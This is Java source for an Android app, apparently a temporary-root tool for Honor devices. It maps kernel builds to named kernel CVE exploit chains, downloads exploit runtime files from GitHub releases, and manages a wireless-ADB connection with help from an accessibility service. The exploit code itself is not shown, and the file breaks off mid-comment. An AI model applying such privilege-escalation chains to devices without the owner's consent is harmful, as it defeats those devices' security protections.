package com.aap.temproot;

import android.Manifest;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.app.Activity;
import android.app.Dialog;
import android.app.NotificationManager;
import android.app.NotificationChannel;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.ContentValues;
import android.content.Context;
import android.content.DialogInterface;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.content.pm.PackageInfo;
import android.content.SharedPreferences;
import android.content.res.ColorStateList;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.ColorDrawable;
import android.graphics.drawable.Drawable;
import android.graphics.drawable.GradientDrawable;
import android.graphics.drawable.StateListDrawable;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkRequest;
import android.net.nsd.NsdManager;
import android.net.nsd.NsdServiceInfo;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.os.SystemClock;
import android.net.Uri;
import android.provider.MediaStore;
import android.provider.Settings;
import android.provider.DocumentsContract;
import android.system.Os;
import android.system.StructUtsname;
import android.text.InputType;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.Window;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityManager;
import android.view.animation.AccelerateInterpolator;
import android.widget.Button;
import android.widget.CheckBox;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.ImageButton;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import android.util.Base64;
import java.io.BufferedInputStream;
import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.URL;
import java.security.MessageDigest;
import java.text.SimpleDateFormat;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Date;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import org.json.JSONObject;
import rikka.shizuku.Shizuku;

public class MainActivity extends Activity {
    private static final int REQ = 1001;
    private static final int REQ_NOTIF = 1002;
    private static final int REQ_LOG_DIR = 1003;
    private static final int REQ_BOOT_IMG = 1004;
    private static final String NSD_PAIR_TYPE = "_adb-tls-pairing._tcp.";
    private static final String NSD_CONNECT_TYPE = "_adb-tls-connect._tcp.";
    private static final String WORK = "/data/local/tmp/cve99491";
    private static final String REL =
            "6.12.58-android16-6-g142ddad31e60-abogki576095858-4k";
    private static final String HONEY_REL =
            "6.12.81-android16-6-g890797cbdad4-abogki586174351-4k";
    private static final String HONEY_WORK = "/data/local/tmp/honor125";
    private static final String SOFT_REBOOT_CMD =
            "(/data/adb/ksud soft-reboot 2>/dev/null) || setprop ctl.restart zygote";
    private static final String SUKISU_ULTRA_PKG = "com.sukisu.ultra";
    private static final String SUKISU_NOVA_PKG = "com.sukisu.nova";
    private static final int MIN_UPTIME_SEC = 300;
    private static final long MAX_ROOT_UPTIME_SEC = 15 * 60;
    private static final long HONOR90GT_BEST_UPTIME_SEC = 10 * 60;

    private static int C_BG = Color.parseColor("#090B0D");
    private static int C_CARD = Color.parseColor("#101316");
    private static int C_STROKE = Color.parseColor("#1E252B");
    private static int C_TEXT = Color.parseColor("#ECF0F2");
    private static int C_MUTED = Color.parseColor("#7E8993");
    private static int C_ACCENT = Color.parseColor("#A8D5BA");
    private static int C_ACCENT_DIM = Color.parseColor("#2A4035");
    private static int C_ACCENT_FG = Color.parseColor("#090B0D");
    private static int C_WARN = Color.parseColor("#D8B36C");
    private static int C_RED = Color.parseColor("#D88F8F");
    private static int C_BTN = Color.parseColor("#171C20");
    private static int C_ROW = Color.parseColor("#0D1013");
    private static int C_ROW_CURRENT = Color.parseColor("#15211A");
    private static int C_BG_TOP = Color.parseColor("#0C1013");
    private static int C_CARD_TOP = Color.parseColor("#12171A");
    private static int C_CARD_BOTTOM = Color.parseColor("#0E1215");
    private static int C_BTN_DISABLED = Color.parseColor("#111518");
    private static int C_BTN_PRESSED = Color.parseColor("#20272D");
    private static int C_ACCENT_DISABLED = Color.parseColor("#3B4F43");
    private static int C_ACCENT_PRESSED = Color.parseColor("#93C3A8");
    private static int C_HERO_BG_TOP = Color.parseColor("#173D29");
    private static int C_HERO_BG_BOTTOM = Color.parseColor("#0A1F15");
    private static int C_HERO_STROKE = Color.parseColor("#2A5B3E");
    private static int C_HERO_TEXT = Color.parseColor("#F2FAF5");
    private static int C_HERO_MUTED = Color.parseColor("#9CBCA9");
    private static int C_HERO_BADGE = Color.parseColor("#62E28F");
    private static int C_HERO_BADGE_FG = Color.parseColor("#052112");
    private static int C_HERO_STATE_BG = Color.parseColor("#4A1F2A");
    private static int C_HERO_STATE_TEXT = Color.parseColor("#F1B7C0");
    private static int C_HERO_CHECK = Color.parseColor("#62E28F");

    // release, device/source label, status, verified flag
    private static final String[][] KERNELS = {
            {"6.12.58-android16-6-g142ddad31e60-abogki576095858-4k",
                    "HONOR YLP-W00 / AAP-AN00", "已验证", "1"},
            {"6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k",
                    "上游实验适配", "实验适配", "0"},
            {"6.12.81-android16-6-g52d15df5db87-abogki576042287-4k",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.12.38-android16-5-g4b3671e1f5b7-abogki460618149-4k",
                    "荣耀 Magic8 Pro Air / LDY-AN00", "实验适配", "0"},
            {"6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k",
                    "荣耀 X70i / ABR-AN00", "实验适配", "0"},
            {"6.12.23-android16-5-gcd85666d7884-abogki452537391-4k",
                    "荣耀 Magic9 / MLY-AN00", "实验适配", "0"},
            {"6.18.21-android17-5-gfee2325de189-abogki572422516-4k",
                    "上游实验适配", "实验适配", "0"},
            {"6.18.21-android17-5-g928d1bb4f1d7-abogki542339678-4k",
                    "上游实验适配", "实验适配", "0"},
            {"6.6.89-android15-8-g082e5a98dac1-abogki463734347-4k",
                    "上游实验适配", "实验适配", "0"},
            {"6.1.157-android14-11-g12ec16899c1d",
                    "荣耀 X70 / MTN-AN00", "实验适配", "0"},
            {"6.1.157-android14-11-g19a495a97bff",
                    "上游实验适配", "实验适配", "0"},
            {"6.1.157-android14-11-g2646292297b1",
                    "上游实验适配", "实验适配", "0"},
            {"6.12.81-android16-6-g890797cbdad4-abogki586174351-4k",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.6.139-android15-8-g160d27909d27-abogki586174352-4k",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"5.15.194-android13-8-00038-g853eb7b6b965-ab15936612",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.1.157-android14-11-g0587e0ec075e",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.1.157-android14-11-g17aaa32c57d4",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.1.157-android14-11-g2089e0a5e930",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.1.157-android14-11-gce4c681b9fb2",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.1.157-android14-11-ge27fb19dd3b8",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.1.157-android14-11-geea2a15bc40e",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.1.157-android14-11-gff6ee03ef986",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.18.21-android17-5-gd8d5fa48deb7-abogki586114169-4k",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.6.118-android15-8-gc901ea41aa32-ab15981388-4k",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.6.139-android15-8-g51a21ba1eeac-abogki583315530-4k",
                    "HOneClick 125 / SukiSU Nova", "实验适配", "0"},
            {"6.6.118-android15-8-g554929766a0d-abogki544555896-4k",
                    "荣耀 600 / MEY-AN00 / MEP-AN00 / AAK-AN00", "实验适配", "0"},
            {"6.6.118-android15-8-g893e848657cc-4k",
                    "荣耀 LYN-AN00", "实验适配", "0"},
            {"6.6.118-android15-8-gf17133276a57-abogki518694926-4k",
                    "荣耀 GT Pro / VKJ-AN90", "实验适配", "0"},
            {"6.6.118-android15-8-ga812a1946391-abogki576098434-4k",
                    "荣耀 WIN RT / X70 Pro Max", "实验适配", "0"},
            {"6.1.157-android14-11-g8d63307071ad",
                    "荣耀 200 Pro", "实验适配", "0"},
            {"6.1.157-android14-11-g7d3922fade43",
                    "荣耀 200 Pro", "实验适配", "0"},
            {"6.1.157-android14-11-g3306a328b7be",
                    "荣耀 400 Pro / DNP-AN00", "实验适配", "0"},
            {"6.1.157-android14-11-g77f76e323a02",
                    "荣耀 Magic V3 / FCP-AN00", "实验适配", "0"},
            {"6.1.157-android14-11-g84ffa64b710b",
                    "荣耀 Magic6 / BVL-AN00", "实验适配", "0"},
            {"6.1.157-android14-11-g08de1e2b38ba",
                    "荣耀 GT / AMG-AN00", "实验适配", "0"},
            {"6.1.157-android14-11-g8ad5c88ab453",
                    "荣耀 X70 / MTN-AN00", "实验适配", "0"},
            {"6.1.99-android14-11-g54d40b4fb287",
                    "荣耀 400 Pro / DNP-AN00", "实验适配", "0"},
            {"6.1.99-android14-11-g5859fbdbad8c",
                    "荣耀 GT / AMG-AN00", "实验适配", "0"},
            {"6.1.99-android14-11-gce84935796c9",
                    "荣耀 Magic6 / BVL-AN00", "实验适配", "0"},
            {"5.10.236-android12-9-00006-g71f3aedc8b92-ab14427738",
                    "荣耀 90 / REA-NX9", "实验适配", "0"},
            {"5.15.194-android13-8-gd1cdcc28f0f7",
                    "荣耀 90 GT / MAG-AN00", "实验适配", "0"},
            {"5.15.104-android13-8-gaca42938ab0b",
                    "荣耀 90 GT / MAG-AN00", "需本机适配", "0"}
    };

    // device name, model code, verification note, kernel short build
    private static final String[][] MODELS = {
            {"荣耀 WIN", "AAP-AN00", "当前设备 · 已验证", "g142"},
            {"荣耀 MagicPad 3 Pro 13.3 英寸", "YLP-W00", "上游已验证", "g142"}
    };

    // Public model/kernel mappings; these are experimental until a matching
    // payload is validated on the exact kernel build.
    private static final String[][] EXPERIMENTAL_MODELS = {
            {"荣耀 Magic9", "MLY-AN00", "实验适配", "g142 / g3a7ac"},
            {"荣耀 Magic9 Pro Max", "WKL-AN20 / WKL-AN80", "实验适配", "g928 / gfee"},
            {"荣耀 Magic8 Pro Air", "LDY-AN00", "实验适配", "g4b36"},
            {"荣耀 Magic8 Pro", "BKQ-AN10", "实验适配", "g3a7ac"},
            {"荣耀 WIN RT", "AAK-AN00", "实验适配", "g082e5"},
            {"荣耀 WIN RT2", "BRT-AN00", "实验适配", "g3a7ac"},
            {"荣耀 GT", "AMG-AN00", "实验适配", "g264"},
            {"荣耀 X70", "MTN-AN00", "实验适配", "g19a"}
    };
    // model name, model code, kernel short build
    private static final String[][] MODEL_VERSIONS = {
            {"荣耀 WIN", "AAP-AN00", "g142"},
            {"荣耀 WIN", "AAP-AN00", "g890797"},
            {"荣耀 MagicPad 3 Pro 13.3 英寸", "YLP-W00", "g142"},
            {"荣耀 MagicPad 3 Pro 13.3 英寸", "YLP-W00", "g3a7ac"},
            {"荣耀 MagicPad 3 Pro 13.3 英寸", "YLP-W00", "gfde"},
            {"荣耀 MagicPad 3 Pro 13.3 英寸", "YLP-W00", "g890797"},
            {"荣耀 Magic9", "MLY-AN00", "g142"},
            {"荣耀 Magic9", "MLY-AN00", "g3a7ac"},
            {"荣耀 Magic9", "MLY-AN00", "g890797"},
            {"荣耀 Magic9 Pro Max", "WKL-AN20 / WKL-AN80", "g928"},
            {"荣耀 Magic9 Pro Max", "WKL-AN20 / WKL-AN80", "gfee"},
            {"荣耀 Magic8 Pro Air", "LDY-AN00", "g4b36"},
            {"荣耀 Magic8 Pro Air", "LDY-AN00", "g890797"},
            {"荣耀 Magic8 Pro", "BKQ-AN10", "g3a7ac"},
            {"荣耀 Magic8 Pro", "BKQ-AN10", "g890797"},
            {"荣耀 WIN RT", "AAK-AN00", "g082e5"},
            {"荣耀 WIN RT", "AAK-AN00", "g160d279"},
            {"荣耀 WIN RT2", "BRT-AN00", "g3a7ac"},
            {"荣耀 WIN RT2", "BRT-AN00", "g890797"},
            {"荣耀 GT", "AMG-AN00", "g264"},
            {"荣耀 X70", "MTN-AN00", "g19a"},
            {"荣耀 200", "ELI-AN00 / N09 / N39 / N39I / TN00", "g853eb"},
            {"荣耀 Magic V3", "FCP-AN10 / AN20 / N49", "g0587e0"},
            {"荣耀 MagicPad 3 12.5 英寸", "CGL-W00 / W10 / W60", "g17aaa3"},
            {"荣耀 MagicPad 3 13.3 英寸", "CGA-W00 / W09", "g2089e0"},
            {"荣耀 MagicPad 2 12.3 / 平板 GT Pro 12.3",
                    "ROD2-W09 / W69", "gce4c6"},
            {"荣耀 400 Pro", "DNP-AN00 / N09 / N39", "ge27fb1"},
            {"荣耀 Magic6", "BVL-AN00 / AN16 / AN20 / N19 / N49 / N59", "geea2a15bc40e"},
            {"荣耀平板 10 Pro 11.5 / V9 11.5 / GT 11.5",
                    "ROL-W00 / W10 / W60", "gff6ee0"},
            {"荣耀 Magic9 超能版", "MLM-AN00", "g52d15"},
            {"荣耀 WIN2", "BRM-AN00", "gd8d5f"},
            {"荣耀 600 Super", "VKJ-AN00 / AN90", "gc901e"},
            {"荣耀 WIN Turbo2", "BRS-AN00", "g51a21"},
            {"荣耀 600", "MEY-AN00 / MEP-AN00 / AAK-AN00", "g554929"},
            {"荣耀 LYN-AN00", "LYN-AN00", "g893e848"},
            {"荣耀 GT Pro", "VKJ-AN90", "gf171"},
            {"荣耀 200 Pro", "—", "g8d633"},
            {"荣耀 200 Pro", "—", "g7d392"},
            {"荣耀 400 Pro", "DNP-AN00 / N09 / N39", "g3306"},
            {"荣耀 400 Pro", "DNP-AN00 / N09 / N39", "g54d40"},
            {"荣耀 Magic V3", "FCP-AN10 / AN20 / N49", "g77f76"},
            {"荣耀 Magic6", "BVL-AN00 / AN16 / AN20 / N19 / N49 / N59", "g84ffa"},
            {"荣耀 Magic6", "BVL-AN00 / AN16 / AN20 / N19 / N49 / N59", "gce849"},
            {"荣耀 GT", "AMG-AN00", "g08de"},
            {"荣耀 GT", "AMG-AN00", "g5859"},
            {"荣耀 WIN RT", "AAK-AN00", "ga812"},
            {"荣耀 X70 Pro Max", "PPG-AN00", "ga812"},
            {"荣耀 X70", "MTN-AN00", "g8ad5"},
            {"荣耀 X70", "MTN-AN00", "g12ec16899c1d"},
            {"荣耀 Magic9", "MLY-AN00", "gcd85666d7884"},
            {"荣耀 X70i", "ABR-AN00", "gfde7767f6ef6"},
            {"荣耀 90", "REA-NX9", "g71f3aedc8b92"},
            {"荣耀 90 GT", "MAG-AN00", "gd1cdcc28f0f7"},
            {"荣耀 90 GT", "MAG-AN00", "gaca42938ab0b"}
    };
    private static final String AAP_MODEL = "AAP-AN00";
    private static final String CHAIN_99491 = "cve99491";
    private static final String CHAIN_53361 = "cve53361";
    private static final String CHAIN_98260 = "cve98260";
    private static final String CHAIN_143204 = "cve143204";
    private static final String CHAIN_43499 = "cve43499";
    private static final String CVE_DATE_99491 = "2026-11-19";
    private static final String CVE_DATE_98260 = "2026-10-06";
    private static final String CVE_DATE_53361 = "2026-07-04";
    private static final String CVE_DATE_143204 = "2026-12-28";
    private static final String CVE_DATE_43499 = "—";
    private static final String UPDATE_REPO = "LJ6776/HonorTempRoot";
    private static final String GITHUB_URL = "https://github.com/LJ6776/HonorTempRoot";
    private static final String DEVICE_FILES_PAGE =
            "https://github.com/LJ6776/HonorTempRoot/releases/tag/device-resources-6.12.81";
    private static final String DEVICE_FILES_BASE =
            "https://github.com/LJ6776/HonorTempRoot/releases/download/device-resources-6.12.81/";
    private static final String DEVICE_FILES_FINGERPRINT =
            "HONOR/AAP-AN00/HNAAP:17/HONORAAP-AN00/11DLDLD125C00E125:user/release-keys";
    private static final String DEVICE_FILES_TAG = "device-resources-6.12.81";
    private static final String DEVICE_FILES_TAG_90GT = "device-resources-90gt-11.0.0.125";
    private static final String DEVICE_FILES_FINGERPRINT_90GT =
            "HONOR/MAG-AN00/HNMAG:17/HONORMAG-AN00/11DLDLD125SP1C00E125:user/release-keys";
    private static final String ADAPT_RUNTIME_VERSION = "2";
    private static final String ADAPT_RUNTIME_TAG = "adapt-runtime-v2";
    private static final String ADAPT_RUNTIME_ASSET = "adapt-runtime-arm64-v2.tar.gz";
    private static final String ADAPT_RUNTIME_URL =
            "https://github.com/LJ6776/HonorTempRoot/releases/download/"
                    + ADAPT_RUNTIME_TAG + "/" + ADAPT_RUNTIME_ASSET;
    private static final String ADAPT_RUNTIME_SHA =
            "cf915ef29670b56566cfee83adcf45a4e16ed471e95093e2eb738280853b25cd";
    private static final long ADAPT_RUNTIME_EXPECTED_BYTES = 29139312L;
    private static final String ADAPT_RUNTIME_DIR = "/data/local/tmp/adaptenv";
    private static final String[][] DEVICE_IMAGE_FILES = {
            {"boot_a.img", "A", "96 MB", "boot",
                    "6b445fff83128ca1fd75d850d5463b68deb68c6518905f672048bb7b01c1c99f"},
            {"init_boot_a.img", "A", "8.0 MB", "init_boot",
                    "69c3657244c2f857a5707eb89bce020c65bb809019d5aafe1628a97886cd664b"},
            {"vendor_boot_a.img", "A", "96 MB", "vendor_boot",
                    "d5360e82e4b11c3d9740d89f6b6b0b71e2e1daf82e383154195b15b0c17f8f62"},
            {"boot_b.img", "B", "96 MB", "boot",
                    "6b445fff83128ca1fd75d850d5463b68deb68c6518905f672048bb7b01c1c99f"},
            {"init_boot_b.img", "B", "8.0 MB", "init_boot",
                    "69c3657244c2f857a5707eb89bce020c65bb809019d5aafe1628a97886cd664b"},
            {"vendor_boot_b.img", "B", "96 MB", "vendor_boot",
                    "d5360e82e4b11c3d9740d89f6b6b0b71e2e1daf82e383154195b15b0c17f8f62"},
            {"vmlinux.btf", "通用", "6.8 MB", "内核 BTF",
                    "a041ccb6e901a45e12f6b928d8b452333312784b6b2e9563e188e2768e8c81e4"},
            {"kernel-config.gz", "通用", "48 KB", "内核配置",
                    "ae88c5277b1a64afa7724ff8da0a1dca77f055d1b39f6b480e24e83b6e54674b"}
    };
    // HONOR 90 GT (MAG-AN00) 11.0.0.125 (SP1C00E125R8P2), kernel 5.15.194 gd1cdcc28f0f7.
    private static final String[][] DEVICE_IMAGE_FILES_90GT = {
            {"boot_a.img", "A", "96 MB", "boot",
                    "62e778d4d1b35fab4ea0eecdbcfa0567b4dd560ecb594a60b878ec320a761657"},
            {"init_boot_a.img", "A", "8.0 MB", "init_boot",
                    "829564fea530d3b15c239bbde1fd446614695112c67750b0d1567764c884cb0a"},
            {"vendor_boot_a.img", "A", "96 MB", "vendor_boot",
                    "545a70bccd51c74973c8ca91e754d02a8348cfa102ce697b558fa31032e4a270"},
            {"dtbo_a.img", "A", "48 MB", "dtbo",
                    "00e9b8d669cbf72b2486cfe96264f5072d851935e37a369c9ba3e004116c9119"},
            {"vbmeta_a.img", "A", "1.0 MB", "vbmeta",
                    "61f1e4db973bbe4d4d4c3f1cecc7cdb03ff99428a7e0fb5bff569ed6a8000dfa"},
            {"vbmeta_system_a.img", "A", "1.0 MB", "vbmeta_system",
                    "f75e3521c4317194a7d5f276a1316754acc987626e9d0c62ccd24d6219f09689"},
            {"vbmeta_vendor_a.img", "A", "1.0 MB", "vbmeta_vendor",
                    "cfe4484f0e6930f64f98d5176364115c15e5cd434b8269477583f596ab647cc4"},
            {"boot_b.img", "B", "96 MB", "boot",
                    "62e778d4d1b35fab4ea0eecdbcfa0567b4dd560ecb594a60b878ec320a761657"},
            {"init_boot_b.img", "B", "8.0 MB", "init_boot",
                    "829564fea530d3b15c239bbde1fd446614695112c67750b0d1567764c884cb0a"},
            {"vendor_boot_b.img", "B", "96 MB", "vendor_boot",
                    "545a70bccd51c74973c8ca91e754d02a8348cfa102ce697b558fa31032e4a270"},
            {"dtbo_b.img", "B", "48 MB", "dtbo",
                    "00e9b8d669cbf72b2486cfe96264f5072d851935e37a369c9ba3e004116c9119"},
            {"vbmeta_b.img", "B", "1.0 MB", "vbmeta",
                    "61f1e4db973bbe4d4d4c3f1cecc7cdb03ff99428a7e0fb5bff569ed6a8000dfa"},
            {"vbmeta_system_b.img", "B", "1.0 MB", "vbmeta_system",
                    "f75e3521c4317194a7d5f276a1316754acc987626e9d0c62ccd24d6219f09689"},
            {"vbmeta_vendor_b.img", "B", "1.0 MB", "vbmeta_vendor",
                    "cfe4484f0e6930f64f98d5176364115c15e5cd434b8269477583f596ab647cc4"},
            {"vmlinux.btf", "通用", "6.0 MB", "内核 BTF",
                    "a8a30c7e97b07d895836fcebb7d8151506efcea464977395aa20906e7566844a"},
            {"kernel-config.gz", "通用", "43 KB", "内核配置",
                    "f09fc96a1e0796cf4ed0a70455b7c18aeae948f5ebd2689e9f28210b6c9060f0"}
    };
    private static final String SHIZUKU_URL =
            "https://github.com/RikkaApps/Shizuku/releases/latest";
    private static final String SHIZUKU_NEXT_URL =
            "https://github.com/rushiranpise/Shizuku-Next/releases/latest";
    private static final String[] KERNELS_98260 = {
            REL,
            "6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k",
            "6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k"
    };
    private static final String[] KERNELS_143204 = {
            "6.12.81-android16-6-g890797cbdad4-abogki586174351-4k",
            "6.12.58-android16-6-g142ddad31e60-abogki576095858-4k",
            "5.15.194-android13-8-gd1cdcc28f0f7"
    };
    private static final String[] KERNELS_43499 = {
            "5.10.236-android12-9-00006-g71f3aedc8b92-ab14427738"
    };
    // HOneClick 2.1 Beta 2 kernels that route through the 99491 exp125 chain.
    // Each label maps to exp/<label>, lkm/<label>.ko and syms/<label>.txt.
    private static final String[][] HONEY_KERNELS = {
            {"5.15.194-android13-8-00038-g853eb7b6b965-ab15936612", "ELI-125"},
            {"6.1.157-android14-11-g0587e0ec075e", "FCP-125"},
            {"6.1.157-android14-11-g17aaa32c57d4", "CGL-125"},
            {"6.1.157-android14-11-g2089e0a5e930", "CGA-125"},
            {"6.1.157-android14-11-gce4c681b9fb2", "ROD2-125"},
            {"6.1.157-android14-11-ge27fb19dd3b8", "DNP-125"},
            {"6.1.157-android14-11-geea2a15bc40e", "BVL-125"},
            {"6.1.157-android14-11-gff6ee03ef986", "ROL-125"},
            {"6.12.81-android16-6-g52d15df5db87-abogki576042287-4k", "MLM-125"},
            {"6.12.81-android16-6-g890797cbdad4-abogki586174351-4k", "AAP-125"},
            {"6.18.21-android17-5-gd8d5fa48deb7-abogki586114169-4k", "BRM-125"},
            {"6.6.118-android15-8-gc901ea41aa32-ab15981388-4k", "VKJ-125"},
            {"6.6.139-android15-8-g160d27909d27-abogki586174352-4k", "AAK-125"},
            {"6.6.139-android15-8-g51a21ba1eeac-abogki583315530-4k", "BRS-125"}
    };

    // CVE-2026-99491 HAPT per-kernel key=value profiles + 226-symbol ko-syms
    // (static profiles from hapt-99491 v2.1.2; adds 6.18.21 / 6.12.38 /
    // 6.12.23 / 6.6.89 / 6.1.157 builds that had no built-in 99491 payload).
    private static final String[][] HAPT_KERNELS = {
            {"6.18.21-android17-5-gfee2325de189-abogki572422516-4k", "gfee2325de189"},
            {"6.18.21-android17-5-g928d1bb4f1d7-abogki542339678-4k", "g928d1bb4f1d7"},
            {"6.12.38-android16-5-g4b3671e1f5b7-abogki460618149-4k", "g4b3671e1f5b7"},
            {"6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k", "gfde7767f6ef6"},
            {"6.12.23-android16-5-gcd85666d7884-abogki452537391-4k", "gcd85666d7884"},
            {"6.6.89-android15-8-g082e5a98dac1-abogki463734347-4k", "g082e5a98dac1"},
            {"6.1.157-android14-11-g19a495a97bff", "g19a495a97bff"},
            {"6.1.157-android14-11-g2646292297b1", "g2646292297b1"},
            {"6.6.118-android15-8-g554929766a0d-abogki544555896-4k", "g554929766a0d"},
            {"6.6.118-android15-8-g893e848657cc-4k", "g893e848657cc"},
            {"6.6.118-android15-8-gf17133276a57-abogki518694926-4k", "gf17133276a57"},
            {"6.1.157-android14-11-g8d63307071ad", "g8d63307071ad"},
            {"6.1.157-android14-11-g7d3922fade43", "g7d3922fade43"},
            {"6.1.157-android14-11-g3306a328b7be", "g3306a328b7be"},
            {"6.1.157-android14-11-g77f76e323a02", "g77f76e323a02"},
            {"6.1.157-android14-11-g84ffa64b710b", "g84ffa64b710b"},
            {"6.1.157-android14-11-g08de1e2b38ba", "g08de1e2b38ba"},
            {"6.1.99-android14-11-g54d40b4fb287", "g54d40b4fb287"},
            {"6.1.99-android14-11-g5859fbdbad8c", "g5859fbdbad8c"},
            {"6.1.99-android14-11-gce84935796c9", "gce84935796c9"}
    };

    // Kernels that use the built-in JSON profile + ko-syms path
    // (ExtractKit ek99491tracefs profiles; MIT License).
    private static final String[][] BUILTIN_JSON_KERNELS = {
            {"6.1.157-android14-11-g12ec16899c1d", "g12ec"},
            {"6.1.157-android14-11-g8ad5c88ab453", "g8ad5"},
            {"6.6.118-android15-8-ga812a1946391-abogki576098434-4k", "ga812"}
    };

    // name, package, engine flavor, official download page
    private static final String[][] MANAGER_CANDIDATES = {
            {"KernelSU", "me.weishu.kernelsu", "kernelsu",
                    "https://github.com/tiann/KernelSU/releases/latest"},
            {"KernelSU Next", "com.rifsxd.ksunext", "next",
                    "https://github.com/KernelSU-Next/KernelSU-Next/releases/latest"},
            {"SukiSU Ultra", "com.sukisu.ultra", "sukisu",
                    "https://sukisu.org/"},
            {"SukiSU Nova", "com.sukisu.nova", "nova",
                    "https://github.com/SukiSU-Nova/SukiSU-Nova/releases/latest"}
    };
    private static final String KERNELSU_PKG = "me.weishu.kernelsu";

    private static final class ManagerInfo {
        final String name, pkg, flavor, url;
        String version;
        boolean installed;
        int versionCode;
        ManagerInfo(String name, String pkg, String flavor, String version, boolean installed,
                    String url) {
            this.name = name;
            this.pkg = pkg;
            this.flavor = flavor;
            this.version = version == null ? "" : version;
            this.installed = installed;
            this.url = url;
        }
    }

    private TextView log, channelStatus;
    private TextView statusCardSubtitle, statusCardPill;
    private boolean resumed;
    private boolean wirelessStatusAnnounced;
    private volatile boolean heartbeatInFlight;
    private long lastHeartbeatElapsed;
    private long lastA11yReopenElapsed;
    private long lastA11yMdnsFallbackElapsed;
    private int a11yReopenCount;
    private final Runnable wirelessStatusPoller = new Runnable() {
        public void run() {
            if (channelStatus == null || !resumed) return;
            syncA11yLogs();
            if (Shell.isAdb() && trackedWifiIp != null && !trackedWifiIp.isEmpty()) {
                String curIp = currentWifiIPv4();
                if (curIp != null && !curIp.isEmpty() && !"127.0.0.1".equals(curIp)
                        && !curIp.equals(trackedWifiIp)) {
                    onWifiNetworkMaybeChanged(false);
                }
            }
            boolean connected = Shell.isAdb() && LocalAdb.isConnected();
            if (connected) {
                stopPairDiscovery();
                stopConnectDiscovery();
                a11yReopenCount = 0;
                if (!wirelessStatusAnnounced) {
                    wirelessStatusAnnounced = true;
                    append("[+] 无线调试已连接\n");
                }
                boolean idle = runBtn == null || runBtn.isEnabled();
                if (idle) {
                    setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
                }
                long nowE = SystemClock.elapsedRealtime();
                if (idle && !heartbeatInFlight && !wifiReconnectInFlight
                        && nowE - lastHeartbeatElapsed >= 4000L) {
                    lastHeartbeatElapsed = nowE;
                    heartbeatInFlight = true;
                    new Thread(new Runnable() {
                        public void run() {
                            boolean alive = false;
                            try { alive = LocalAdb.probeAlive(); } catch (Throwable ignored) {}
                            heartbeatInFlight = false;
                            if (!alive) {
                                wirelessStatusAnnounced = false;
                                if (isA11yConnectOwner()) {
                                    armA11yConnect();
                                    append("[-] 无线调试连接已断开，等待无障碍服务读取端口重连…\n");
                                    setStatus("状态：连接已断开，正在等待无障碍读取端口…", "#D8B36C");
                                } else {
                                    append("[-] 无线调试连接已断开，正在自动重连…\n");
                                    setStatus("状态：无线调试连接已断开，正在自动重连…", "#D8B36C");
                                    String ip = currentWifiIPv4();
                                    if (ip != null && !ip.isEmpty() && !"127.0.0.1".equals(ip)) {
                                        reconnectAdb(ip, "状态：无线调试连接已断开，正在自动重连…", true);
                                    }
                                }
                            }
                        }
                    }).start();
                }
            } else {
                if (wirelessStatusAnnounced) {
                    wirelessStatusAnnounced = false;
                    if (isA11yConnectOwner()) {
                        armA11yConnect();
                        append("[-] 无线调试连接已断开，等待无障碍服务读取端口重连…\n");
                        setStatus("状态：连接已断开，正在等待无障碍读取端口…", "#D8B36C");
                    } else {
                        append("[-] 无线调试连接已断开，正在自动重连…\n");
                        setStatus("状态：无线调试连接已断开，正在自动重连…", "#D8B36C");
                        String ip = currentWifiIPv4();
                        if (ip != null && !ip.isEmpty() && !"127.0.0.1".equals(ip)) {
                            reconnectAdb(ip, "状态：无线调试连接已断开，正在自动重连…", true);
                        }
                    }
                }
                SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
                boolean a11yArmed = Shell.isAdb() && isPairingA11yBound()
                        && sp.getBoolean("connect_port_auto_armed", false);
                boolean idle = runBtn == null || runBtn.isEnabled();
                if (a11yArmed && idle) {
                    long nowE = SystemClock.elapsedRealtime();
                    long armedAtMs = sp.getLong("connect_port_auto_armed_time", 0);
                    // The ROM often hides the port from the Wireless debugging
                    // page even though the port is still listening; when the
                    // a11y service has not read a port after 8 s, fall back to
